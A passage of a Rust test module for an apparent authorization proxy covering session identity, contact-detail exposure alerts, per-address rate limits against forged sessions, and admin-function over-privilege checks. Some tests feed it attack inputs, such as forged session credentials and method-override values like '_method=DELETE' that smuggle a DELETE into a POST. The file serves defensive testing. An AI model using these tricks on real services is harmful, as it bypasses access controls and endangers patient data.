        let user = tag.user.clone().expect("the user is tagged");
        assert_eq!(user.len(), 16);
        assert!(
            user.bytes()
                .all(|byte| byte.is_ascii_digit() || (b'a'..=b'f').contains(&byte))
        );
        // The id itself never reaches the record.
        assert!(
            !serde_json::to_string(&alice.record.trace)
                .unwrap()
                .contains("DR-A")
        );

        judge.observe(&site, &home_for("bob", br#"{"doctor":{"id":"DR-B"}}"#));
        let bob = judge
            .judge(&site, &get("/api/patients", None, Some("bob"), 2))
            .await;
        let bob_tag = identity_of(&bob.record).expect("bob's session shows its identity");
        assert_ne!(bob_tag.user, tag.user, "another account is another user");
        assert_eq!(
            bob_tag.role, None,
            "a response without a role declares none"
        );

        // The next identity response that declares another user starts the context over (docs/01
        // section 1.2, B1): what the session was shown and the role it had belong to the first
        // user. Only the new user is known now, and the role is not carried over.
        judge.observe(&site, &home_for("alice", br#"{"doctor":{"id":"DR-C"}}"#));
        let switched = judge
            .judge(&site, &get("/api/patients", None, Some("alice"), 3))
            .await;
        let switched_tag = identity_of(&switched.record).expect("alice still shows an identity");
        assert_ne!(switched_tag.user, tag.user);
        assert_eq!(switched_tag.role, None, "the first user's role is not kept");
    }

    /// A site whose comment list names each author, a doctor, as a user-class object, next to the
    /// `GET /api/home` that declares the session's own doctor (docs/07 section 7.9.17).
    fn comment_site() -> SiteSpec {
        site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"doctor","name":"医生"}],
                "slots":[
                    {"key":"GET /api/home doctor.id","class":"doctor","source":"admin","identity":"user"},
                    {"key":"GET /api/comments comments[].author.id","class":"doctor","source":"admin"}
                ]}"#,
        )
    }

    /// The same site without any identity or object position.
    fn plain_site() -> SiteSpec {
        site("")
    }

    /// A successful `GET /api/comments` answered to `credential` with `body`.
    fn comments_for<'a>(credential: &'a str, body: &'a [u8]) -> Observation<'a> {
        Observation {
            path: "/api/comments",
            body,
            ..list_response(credential, 0)
        }
    }

    #[tokio::test]
    async fn another_doctors_contact_details_are_alerted_and_nothing_is_refused() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = comment_site();
        judge.observe(&site, &home_for("alice", br#"{"doctor":{"id":"DR-A"}}"#));
        let by_b = br#"{"comments":[{"id":"CM-1","author":{"id":"DR-B","name":"B","phone":"13800000002","email":"dr-b@emr.example"}}]}"#;
        let shown = judge.observe(&site, &comments_for("alice", by_b));
        let found = shown
            .exposure
            .clone()
            .expect("another doctor's contact details are an exposure");
        assert_eq!(
            found.users,
            vec!["GET /api/comments comments[].author.id".to_owned()]
        );
        assert_eq!(found.attributes.len(), 2, "the phone and the email");
        // The alert keeps positions and kinds, never the values.
        assert!(
            !serde_json::to_string(&shown)
                .unwrap()
                .contains("13800000002")
        );

        // The session's own doctor is not another, so its contact details alert nothing.
        let own = br#"{"comments":[{"id":"CM-2","author":{"id":"DR-A","name":"A","phone":"13800000001"}}]}"#;
        assert_eq!(
            judge.observe(&site, &comments_for("alice", own)).exposure,
            None
        );
        // A session that has not shown its doctor cannot tell whose the author is.
        assert_eq!(
            judge.observe(&site, &comments_for("carol", by_b)).exposure,
            None
        );
        // A site without identity positions states no exposure at all.
        let plain = plain_site();
        judge.observe(&plain, &home_for("dave", br#"{"doctor":{"id":"DR-D"}}"#));
        assert_eq!(
            judge.observe(&plain, &comments_for("dave", by_b)).exposure,
            None
        );
    }

    #[tokio::test]
    async fn an_id_the_request_named_still_raises_the_exposure_alert() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = comment_site();
        judge.observe(&site, &home_for("alice", br#"{"doctor":{"id":"DR-A"}}"#));
        // The client named DR-B, a turned-down value, so the response echoes it. The echo keeps
        // the value out of learning, but the origin still discloses DR-B's contact details.
        let echoed = [judge.key.mac("value", b"DR-B")];
        let by_b = br#"{"comments":[{"id":"CM-1","author":{"id":"DR-B","name":"B","phone":"13800000002","email":"dr-b@emr.example"}}]}"#;
        let shown = judge.observe(
            &site,
            &Observation {
                echo: &echoed,
                ..comments_for("alice", by_b)
            },
        );
        assert!(
            shown.exposure.is_some(),
            "an echoed id still discloses its contact details"
        );
    }

    #[tokio::test]
    async fn an_echo_or_a_list_of_ids_declares_no_identity() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = identity_site();
        // The client sent DR-B and the origin echoes it back: an echo is not who the session is.
        let sent = [judge.key.mac("value", b"DR-B")];
        judge.observe(
            &site,
            &Observation {
                sent: &sent,
                echo: &[],
                ..home_for("alice", br#"{"doctor":{"id":"DR-B"}}"#)
            },
        );
        let echoed = judge
            .judge(&site, &get("/api/patients", None, Some("alice"), 1))
            .await;
        assert_eq!(identity_of(&echoed.record), None);

        // A response that lists several ids does not say which one is the session's: a site whose
        // list position is the identity.
        let list = SiteSpec::from_json(
            r#"{"name":"list","hosts":["list.test"],"origin":"http://o:1","session":{"cookie":"SID"},
               "entries":["/login","/api/home","/api/patients"],"mode":"enforce",
               "objects":{"classes":[{"id":"doctor","name":"医生"}],
                 "slots":[{"key":"GET /api/home [].id","class":"doctor","source":"admin","identity":"user"}]}}"#,
        )
        .unwrap();
        judge.observe(
            &list,
            &home_for("carol", br#"[{"id":"DR-A"},{"id":"DR-B"}]"#),
        );
        let several = judge
            .judge(&list, &get("/api/patients", None, Some("carol"), 2))
            .await;
        assert_eq!(identity_of(&several.record), None);
        judge.observe(
            &list,
            &home_for("carol", br#"[{"id":"DR-A"},{"id":"DR-A"}]"#),
        );
        let once = judge
            .judge(&list, &get("/api/patients", None, Some("carol"), 3))
            .await;
        assert!(
            identity_of(&once.record).is_some(),
            "one distinct id is the session's"
        );
    }

    #[tokio::test]
    async fn a_site_without_identity_positions_writes_no_identity() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(
            &site,
            &home_for("alice", br#"{"doctor":{"id":"DR-A"},"role":"admin"}"#),
        );
        let verdict = judge
            .judge(&site, &get("/api/patients", None, Some("alice"), 1))
            .await;
        let trace = serde_json::to_value(&verdict.record.trace).unwrap();
        assert!(trace["session"].get("identity").is_none());
    }

    /// A site whose object map says what the positions of the kind tests carry:
    /// appointments and `/doctor/{id}` are doctors, `/api/docs` and `/docs/{id}`
    /// and record attachments are documents.
    fn kinds_site() -> SiteSpec {
        site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"doctor","name":"医生"},{"id":"document","name":"文档"}],
                "slots":[
                    {"key":"GET /api/appointments [].doc_id","class":"doctor","source":"rule"},
                    {"key":"GET /doctor/{id} path[1]","class":"doctor","source":"admin"},
                    {"key":"GET /api/docs [].id","class":"document","source":"admin"},
                    {"key":"GET /docs/{id} path[1]","class":"document","source":"admin"},
                    {"key":"GET /api/records/{id} attachments[].doc_id","class":"document","source":"rule"}
                ]}"#,
        )
    }

    /// A successful response of `path` to alice's session.
    fn shown_by(path: &'static str, body: &'static [u8]) -> Observation<'static> {
        Observation {
            path,
            body,
            ..list_response("alice", 0)
        }
    }

    #[tokio::test]
    async fn a_doctor_shown_as_a_doctor_is_allowed_without_jev_and_says_so() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = kinds_site();
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/appointments", br#"[{"doc_id":2}]"#));
        let verdict = judge
            .judge(&site, &get("/doctor/2", None, Some("alice"), 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        let value = &verdict.record.trace.values[1];
        assert_eq!(value.slot.as_deref(), Some("GET /doctor/{id} path[1]"));
        assert_eq!(value.object.as_deref(), Some("doctor"));
        assert_eq!(
            value.object_from,
            Some(xshield_core::context::ObjectFrom::Map)
        );
        assert_eq!(value.sources[0].object.as_deref(), Some("doctor"));
    }

    #[tokio::test]
    async fn a_document_id_is_not_a_doctor_and_jev_is_told_both_kinds() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = kinds_site();
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/docs", br#"[{"id":5}]"#));
        let verdict = judge
            .judge(&site, &get("/doctor/5", None, Some("alice"), 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 1);
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "5")
            .unwrap();
        assert!(!value.verified);
        let sent = fake.sent.lock().unwrap();
        assert!(sent[0].contains(r#""object":"doctor""#));
        assert!(sent[0].contains("id @ GET /api/docs [document]"));
    }

    #[tokio::test]
    async fn a_doctor_id_is_not_a_document_on_a_document_route() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = kinds_site();
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/appointments", br#"[{"doc_id":2}]"#));
        let verdict = judge
            .judge(&site, &get("/docs/2", None, Some("alice"), 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_document_attachment_is_judged_by_its_own_kind() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = kinds_site();
        confirm(&judge, &site, "alice");
        judge.observe(
            &site,
            &shown_by("/api/records/7", br#"{"attachments":[{"doc_id":5}]}"#),
        );
        // Named as a doctor: the attachment is a document, so Jev decides.
        let as_doctor = judge
            .judge(&site, &get("/doctor/5", None, Some("alice"), 1_000))
            .await;
        assert_eq!(as_doctor.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 1);
        // Named as a document: the same value is allowed without Jev.
        let as_document = judge
            .judge(&site, &get("/docs/5", None, Some("alice"), 2_000))
            .await;
        assert_eq!(as_document.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_mapped_request_still_matches_an_unmapped_position_by_name() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = kinds_site();
        confirm(&judge, &site, "alice");
        // `/api/doctors` is not in the map, so its id is judged by its name.
        judge.observe(&site, &shown_by("/api/doctors", br#"[{"id":3}]"#));
        let verdict = judge
            .judge(&site, &get("/doctor/3", None, Some("alice"), 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    /// A request of `credential` that Jev has to decide: its query value is new to every session.
    async fn ask(
        judge: &Judge<FakeJev>,
        site: &SiteSpec,
        credential: &str,
        tag: &str,
        now_ms: u64,
    ) -> Judgement {
        let query = format!("q={tag}x");
        judge
            .judge(
                site,
                &get("/api/search", Some(&query), Some(credential), now_ms),
            )
            .await
    }

    /// Asserts that the call was refused for the spent call limit and made no Jev call.
    fn assert_call_limited(verdict: &Judgement) {
        assert!(!verdict.forward);
        assert_eq!(verdict.refuse_status, 429);
        assert_eq!(
            verdict.record.trace.refused.as_deref(),
            Some("rate_limited")
        );
        assert_eq!(
            verdict.record.jev.as_ref().unwrap().failure.as_deref(),
            Some("JEV_CALL_LIMIT")
        );
    }

    #[test]
    fn a_client_address_is_grouped_by_its_source() {
        let group = |client: &str| address_group(client).into_owned();
        // An IPv4 address is a group of its own.
        assert_eq!(group("203.0.113.7"), "203.0.113.7");
        assert_ne!(group("203.0.113.7"), group("203.0.113.8"));
        // An IPv6 address is grouped by its first 64 bits, however it is written.
        assert_eq!(
            group("2001:db8:1:2:aaaa::1"),
            group("2001:db8:1:2:bbbb:cccc:dddd:eeee")
        );
        assert_eq!(group("2001:0db8:0001:0002::1"), group("2001:db8:1:2::1"));
        assert_ne!(group("2001:db8:1:2::1"), group("2001:db8:1:3::1"));
        assert_ne!(group("2001:db8:1:2::1"), group("2001:db9:1:2::1"));
        // An IPv4-mapped IPv6 address is the IPv4 address it carries.
        assert_eq!(group("::ffff:203.0.113.7"), group("203.0.113.7"));
        assert_eq!(group("::FFFF:203.0.113.7"), group("203.0.113.7"));
        // What is not an address is a group of its own as it stands, and nothing panics.
        for text in [
            "",
            "unknown",
            "2001:db8::zz",
            "203.0.113",
            "999.1.1.1",
            "203.0.113.7:8080",
            "[2001:db8::1]",
            "fe80::1%eth0",
            "\0",
            &"9".repeat(10_000),
        ] {
            assert_eq!(group(text), text);
        }
    }

    #[tokio::test]
    async fn addresses_in_one_64_share_the_budget_of_requests_without_a_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"address_calls_per_minute":1}"#);
        let from = |client: &'static str, query: &'static str| RequestFacts {
            client,
            ..get("/login", Some(query), None, 1_000)
        };
        assert!(
            judge
                .judge(&site, &from("2001:db8:1:2::1", "user=zed1x"))
                .await
                .forward
        );
        // Another address of the same /64 spends the same budget.
        assert_call_limited(
            &judge
                .judge(&site, &from("2001:db8:1:2:f::2", "user=zed2x"))
                .await,
        );
        // Another /64, and an IPv4 address, have their own.
        assert!(
            judge
                .judge(&site, &from("2001:db8:1:3::1", "user=zed3x"))
                .await
                .forward
        );
        assert!(
            judge
                .judge(&site, &from("10.0.0.5", "user=zed4x"))
                .await
                .forward
        );
        assert_eq!(fake.calls(), 3);
    }

    #[tokio::test]
    async fn the_sessions_of_one_address_share_ten_times_the_session_limit() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        // Each session may call twice a minute, so the sessions of one address may call twenty
        // times together.
        let site = site(r#","mode":"enforce","advanced":{"session_calls_per_minute":2}"#);
        // The sessions were created from 10.0.0.1 and their requests come from 10.0.0.9: the
        // total follows the address that created them.
        for index in 0..11 {
            confirm_from(&judge, &site, &format!("forged-{index}"), "10.0.0.1");
        }
        confirm_from(&judge, &site, "neighbour", "10.0.0.2");
        for index in 0..10 {
            for call in 0..2 {
                let credential = format!("forged-{index}");
                let tag = format!("s{index}c{call}");
                assert!(ask(&judge, &site, &credential, &tag, 1_000).await.forward);
            }
        }
        assert_eq!(fake.calls(), 20);
        // The eleventh session has not used its own two calls, and is refused all the same.
        assert_call_limited(&ask(&judge, &site, "forged-10", "s10c0", 2_000).await);
        assert_eq!(fake.calls(), 20, "no Jev call was made for it");
        // A session of another address is not affected.
        assert!(ask(&judge, &site, "neighbour", "n0", 2_000).await.forward);
        assert_eq!(fake.calls(), 21);
        // The minute runs out and the address's budget starts again.
        assert!(
            ask(&judge, &site, "forged-10", "s10c1", 62_000)
                .await
                .forward
        );
        assert_eq!(fake.calls(), 22);
    }

    #[tokio::test]
    async fn a_session_over_its_own_limit_does_not_use_up_its_addresses_total() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"session_calls_per_minute":2}"#);
        for index in 0..11 {
            confirm_from(&judge, &site, &format!("forged-{index}"), "10.0.0.1");
        }
        for call in 0..2 {
            assert!(
                ask(&judge, &site, "forged-0", &format!("a{call}"), 1_000)
                    .await
                    .forward
            );
        }
        // The first session goes on asking: each of these is refused by its own limit.
        for call in 2..7 {
            assert_call_limited(&ask(&judge, &site, "forged-0", &format!("a{call}"), 1_500).await);
        }
        // So the nine others can still make their two calls each, which is all that is left of
        // twenty, and the eleventh session finds the total spent.
        for index in 1..10 {
            for call in 0..2 {
                let credential = format!("forged-{index}");
                let tag = format!("s{index}c{call}");
                assert!(ask(&judge, &site, &credential, &tag, 2_000).await.forward);
            }
        }
        assert_eq!(fake.calls(), 20);
        assert_call_limited(&ask(&judge, &site, "forged-10", "s10c0", 3_000).await);
        assert_eq!(fake.calls(), 20);
    }

    #[tokio::test]
    async fn the_budget_of_an_address_without_a_session_and_the_total_of_its_sessions_are_apart() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(
            r#","mode":"enforce","advanced":{"session_calls_per_minute":2,"address_calls_per_minute":3}"#,
        );
        let login = |client: &'static str, index: usize, now_ms: u64| {
            let query = format!("user=zed{index}x");
            let judge = &judge;
            let site = &site;
            async move {
                judge
                    .judge(
                        site,
                        &RequestFacts {
                            client,
                            ..get("/login", Some(&query), None, now_ms)
                        },
                    )
                    .await
            }
        };
        // 10.0.0.1: the sessions spend the whole total of twenty, and requests without a session
        // still have their three calls.
        for index in 0..10 {
            confirm_from(&judge, &site, &format!("forged-{index}"), "10.0.0.1");
        }
        for index in 0..10 {
            for call in 0..2 {
                let credential = format!("forged-{index}");
                let tag = format!("s{index}c{call}");
                assert!(ask(&judge, &site, &credential, &tag, 1_000).await.forward);
            }
        }
        for index in 0..3 {
            assert!(login("10.0.0.1", index, 1_000).await.forward);
        }
        assert_call_limited(&login("10.0.0.1", 3, 1_000).await);
        // 10.0.0.3: requests without a session spend their three calls, and its sessions still
        // have the whole total.
        for index in 10..13 {
            assert!(login("10.0.0.3", index, 1_000).await.forward);
        }
        assert_call_limited(&login("10.0.0.3", 13, 1_000).await);
        confirm_from(&judge, &site, "late", "10.0.0.3");
        for call in 0..2 {
            assert!(
                ask(&judge, &site, "late", &format!("l{call}"), 1_000)
                    .await
                    .forward
            );
        }
        assert_call_limited(&ask(&judge, &site, "late", "l2", 1_000).await);
    }

    #[tokio::test]
    async fn forged_credentials_that_a_public_page_answers_start_sessions_of_their_address() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"session_calls_per_minute":2}"#);
        // The origin answers `GET /login` with 200 whatever the credential: the sessions start,
        // as they have always done, without a Jev call.
        for index in 0..11 {
            let credential = format!("forged-{index}");
            let request = RequestFacts {
                client: "10.0.0.1",
                ..get("/login", None, Some(&credential), 1_000)
            };
            let verdict = judge.judge(&site, &request).await;
            assert!(verdict.forward);
            judge.observe(
                &site,
                &Observation {
                    path: "/login",
                    status: 200,
                    content_type: Some("text/html"),
                    body: b"<html></html>",
                    now_ms: 1_001,
                    ..list_response(&credential, 0)
                },
            );
        }
        assert_eq!(fake.calls(), 0);
        // The first request was judged in its address, which keeps a context of its own (docs/01 section 1.4).
        assert_eq!(judge.session_count(), 12);
        // They are all recorded as made from that one address, so the calls they make together
        // stop at twenty.
        for index in 0..10 {
            for call in 0..2 {
                let credential = format!("forged-{index}");
                let tag = format!("s{index}c{call}");
                assert!(ask(&judge, &site, &credential, &tag, 2_000).await.forward);
            }
        }
        assert_call_limited(&ask(&judge, &site, "forged-10", "s10c0", 2_000).await);
        assert_eq!(fake.calls(), 20);
    }

    /// The objects of a site: its classes and slots (the home page names the role, the patient path is
    /// an object), then `tail`, which is empty or a comma and the members that follow the slots.
    fn objects_with(tail: &str) -> String {
        format!(
            r#"{{"classes":[{{"id":"doctor","name":"医生"}},{{"id":"staff","name":"员工"}},{{"id":"patient","name":"患者"}}],
                "slots":[
                    {{"key":"GET /api/home doctor.id","class":"doctor","source":"admin","identity":"user"}},
                    {{"key":"GET /api/home role","class":"staff","source":"admin","identity":"role"}},
                    {{"key":"DELETE /api/patients/{{id}} path[2]","class":"patient","source":"admin","accepts_public":false,"reliability":"high"}}
                ]{tail}}}"#
        )
    }

    /// The administrator-only functions (docs/07 section 7.9.18): the export and the delete are high, the
    /// search is medium, so it tightens nothing.
    const ADMIN_FUNCTIONS: &str = r#"[
        {"key":"POST /api/admin/export","source":"rule","tier":"admin","reliability":"high"},
        {"key":"DELETE /api/patients/{id}","source":"rule","tier":"admin","reliability":"high"},
        {"key":"GET /api/admin/search","source":"rule","tier":"admin","reliability":"medium"}
    ]"#;

    /// The objects of a site with [`ADMIN_FUNCTIONS`]. `switch` adds `ask_unknown_functions`.
    fn functions_objects(switch: bool) -> String {
        let ask = if switch {
            r#","ask_unknown_functions":true"#
        } else {
            ""
        };
        objects_with(&format!(r#"{ask},"functions":{ADMIN_FUNCTIONS}"#))
    }

    /// A site in `head` (its mode and other settings, starting with a comma) with [`functions_objects`].
    fn functions_site_in(head: &str, switch: bool) -> SiteSpec {
        site(&format!(
            r#"{head},"objects":{}"#,
            functions_objects(switch)
        ))
    }

    fn functions_site(switch: bool) -> SiteSpec {
        functions_site_in(r#","mode":"enforce""#, switch)
    }

    /// A site that asks about unknown functions and lists two of them, with no tier.
    fn asking_site() -> SiteSpec {
        site(
            r#","mode":"enforce","objects":{"ask_unknown_functions":true,"functions":[{"key":"GET /api/patients","source":"rule"},{"key":"GET /api/home","source":"rule"}]}"#,
        )
    }

    /// The `function` of the state Jev was shown for the judgement at `index`, as JSON.
    fn function_shown(fake: &FakeJev, index: usize) -> serde_json::Value {
        let sent = fake.sent.lock().unwrap();
        let body: serde_json::Value = serde_json::from_str(&sent[index]).unwrap();
        body["state"]["request"]["function"].clone()
    }

    #[tokio::test]
    async fn a_non_administrator_on_an_admin_function_is_sent_to_jev_as_an_attempt() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let verdict = judge
            .judge(
                &site,
                &call_as("POST", "/api/admin/export", "doctor-a", 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.refuse_status, 403);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 1);
        assert_eq!(
            function_shown(&fake, 0),
            json!({"tier": "admin", "attempt": "over_privilege"})
        );
        let trace = verdict
            .record
            .trace
            .function
            .clone()
            .expect("the trace names the function");
        assert_eq!(trace.key, "POST /api/admin/export");
        assert_eq!(trace.entry.as_deref(), Some("POST /api/admin/export"));
        assert_eq!(trace.tier.as_deref(), Some("admin"));
        assert_eq!(trace.attempt, Some(Attempt::OverPrivilege));
        assert_eq!(trace.known, None);
    }

    #[tokio::test]
    async fn an_attempt_on_an_admin_function_is_never_fast_allowed_with_verified_values() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        confirm_identity(&judge, &site, "doctor-a");
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7005"}]}"#, "doctor-a"),
        );
        let verdict = judge
            .judge(
                &site,
                &call_as("DELETE", "/api/patients/7005", "doctor-a", 1_000),
            )
            .await;
        assert_ne!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
        let shown_value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7005")
            .expect("the id is traced");
        assert!(shown_value.verified, "the id was shown to the session");
        assert_eq!(
            function_shown(&fake, 0),
            json!({"tier": "admin", "attempt": "over_privilege"})
        );
    }

    #[tokio::test]
    async fn every_batch_of_a_request_on_an_admin_function_carries_the_function() {
        // A request split into batches (docs/02 section 2.4) names its function in each batch's
        // state, not only in the first one.
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        confirm_identity(&judge, &site, "doctor-a");
        let numbers: Vec<String> = (0..8_000).map(|n| n.to_string()).collect();
        let body = format!("[{}]", numbers.join(","));
        let request = RequestFacts {
            method: "POST",
            content_type: Some("application/json"),
            body: body.as_bytes(),
            ..get("/api/admin/export", None, Some("doctor-a"), 1_000)
        };
        let verdict = judge.judge(&site, &request).await;
        assert!(verdict.forward, "{:?}", verdict.record.decision_path);
        assert!(fake.calls() >= 2, "{} calls", fake.calls());
        assert_eq!(
            verdict.record.jev.as_ref().and_then(|jev| jev.batches),
            Some(u16::try_from(fake.calls()).unwrap())
        );
        for index in 0..fake.calls() {
            assert_eq!(
                function_shown(&fake, index),
                json!({"tier": "admin", "attempt": "over_privilege"}),
                "batch {}",
                index + 1
            );
        }
    }

    /// The scripted model of the lab (tests/security-lab/fake_jev.py, plan 3.5): a batch whose values
    /// carry no verified id at the path position is denied, since the id has no evidence in it.
    fn id_unshown_in_a_batch(body: &str) -> Option<(&'static str, &'static str)> {
        let document: serde_json::Value = serde_json::from_str(body).ok()?;
        let carried = document["state"]["request"]["values"]
            .as_array()?
            .iter()
            .any(|value| value["at"] == "path[2]" && value["verified"] == true);
        (!carried).then_some(("DENY", "BENIGN"))
    }

    /// A note of 24 fields of 420 characters and one of 1,500 (docs/02 section 2.4), as a JSON object:
    /// its state is cut into two batches or more.
    fn long_note() -> String {
        let fields: Vec<String> = (0..24)
            .map(|index| format!(r#""field{index:02}":"{}""#, "正常的文字".repeat(84)))
            .collect();
        format!(
            r#"{{{},"remark":"{}"}}"#,
            fields.join(","),
            "正常的文字".repeat(300)
        )
    }

    #[tokio::test]
    async fn every_batch_of_a_note_on_an_id_route_carries_the_verified_id() {
        // The public search showed patient 7005 to the session, and a note takes that sighting. The note
        // is cut into batches (docs/02 section 2.4) and each one names the id in its path, so each one
        // must carry the id with its verification, not only the first.
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        fake.answer_by(id_unshown_in_a_batch);
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        let body = long_note();
        let request = RequestFacts {
            method: "POST",
            content_type: Some("application/json"),
            body: body.as_bytes(),
            ..get("/api/patients/7005/notes", None, Some("alice"), 1_000)
        };
        let verdict = judge.judge(&site, &request).await;
        assert!(verdict.forward, "{:?}", verdict.record.decision_path);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        let batches = verdict
            .record
            .jev
            .as_ref()
            .and_then(|jev| jev.batches)
            .unwrap_or(0);
        assert!(batches >= 2, "{batches} batches");
        assert_eq!(fake.calls(), usize::from(batches));
    }

    #[tokio::test]
    async fn the_same_note_on_a_patient_the_session_was_never_shown_is_refused() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        fake.answer_by(id_unshown_in_a_batch);
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        let body = long_note();
        let request = RequestFacts {
            method: "POST",
            content_type: Some("application/json"),
            body: body.as_bytes(),
            ..get("/api/patients/7006/notes", None, Some("alice"), 1_000)
        };
        let verdict = judge.judge(&site, &request).await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
    }

    #[tokio::test]
    async fn an_attempt_on_an_admin_function_neither_reads_nor_writes_the_allow_cache() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let first = judge
            .judge(
                &site,
                &call_as("POST", "/api/admin/export", "doctor-a", 1_000),
            )
            .await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        let second = judge
            .judge(
                &site,
                &call_as("POST", "/api/admin/export", "doctor-a", 2_000),
            )
            .await;
        assert_eq!(second.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn an_administrator_uses_an_admin_function_as_before() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = functions_site(false);
        judge.observe(
            &site,
            &home_for("root", br#"{"doctor":{"id":"DR-A"},"role":"admin"}"#),
        );
        let exported = judge
            .judge(&site, &call_as("POST", "/api/admin/export", "root", 1_000))
            .await;
        assert_eq!(exported.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        let trace = exported
            .record
            .trace
            .function
            .clone()
            .expect("the trace names the tier");
        assert_eq!(trace.tier.as_deref(), Some("admin"));
        assert_eq!(trace.attempt, None);
        // An unseen reference is still judged, and its state carries no function: the administrator is
        // not an attempt, so the function is left out of the state.
        fake.answer("DENY", "BENIGN");
        let unseen = judge
            .judge(
                &site,
                &call_as("DELETE", "/api/patients/7009", "root", 2_000),
            )
            .await;
        assert_eq!(unseen.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 1);
        assert_eq!(function_shown(&fake, 0), serde_json::Value::Null);
    }

    #[tokio::test]
    async fn an_admin_function_of_medium_reliability_tightens_nothing() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = functions_site(false);
        confirm_identity(&judge, &site, "doctor-a");
        let verdict = judge
            .judge(
                &site,
                &call_as("GET", "/api/admin/search", "doctor-a", 1_000),
            )
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert!(verdict.record.trace.function.is_none());
    }

    #[tokio::test]
    async fn a_method_override_header_is_judged_by_the_stricter_method() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        confirm_identity(&judge, &site, "doctor-a");
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7005"}]}"#, "doctor-a"),
        );
        let overrides = ["delete".to_owned()];
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    method_overrides: &overrides,
                    headers: &[],
                    ..call_as("POST", "/api/patients/7005", "doctor-a", 1_000)
                },
            )
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let trace = verdict
            .record
            .trace
            .function
            .clone()
            .expect("the trace names the function");
        assert_eq!(trace.key, "POST /api/patients/{id}");
        assert_eq!(trace.entry.as_deref(), Some("DELETE /api/patients/{id}"));
        assert_eq!(trace.attempt, Some(Attempt::OverPrivilege));
    }

    #[tokio::test]
    async fn a_method_field_in_the_form_or_the_query_is_judged_by_the_stricter_method() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        confirm_identity(&judge, &site, "doctor-a");
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7005"}]}"#, "doctor-a"),
        );
        let form = RequestFacts {
            content_type: Some("application/x-www-form-urlencoded"),
            body: b"_method=DELETE",
            ..call_as("POST", "/api/patients/7005", "doctor-a", 1_000)
        };
        let in_form = judge.judge(&site, &form).await;
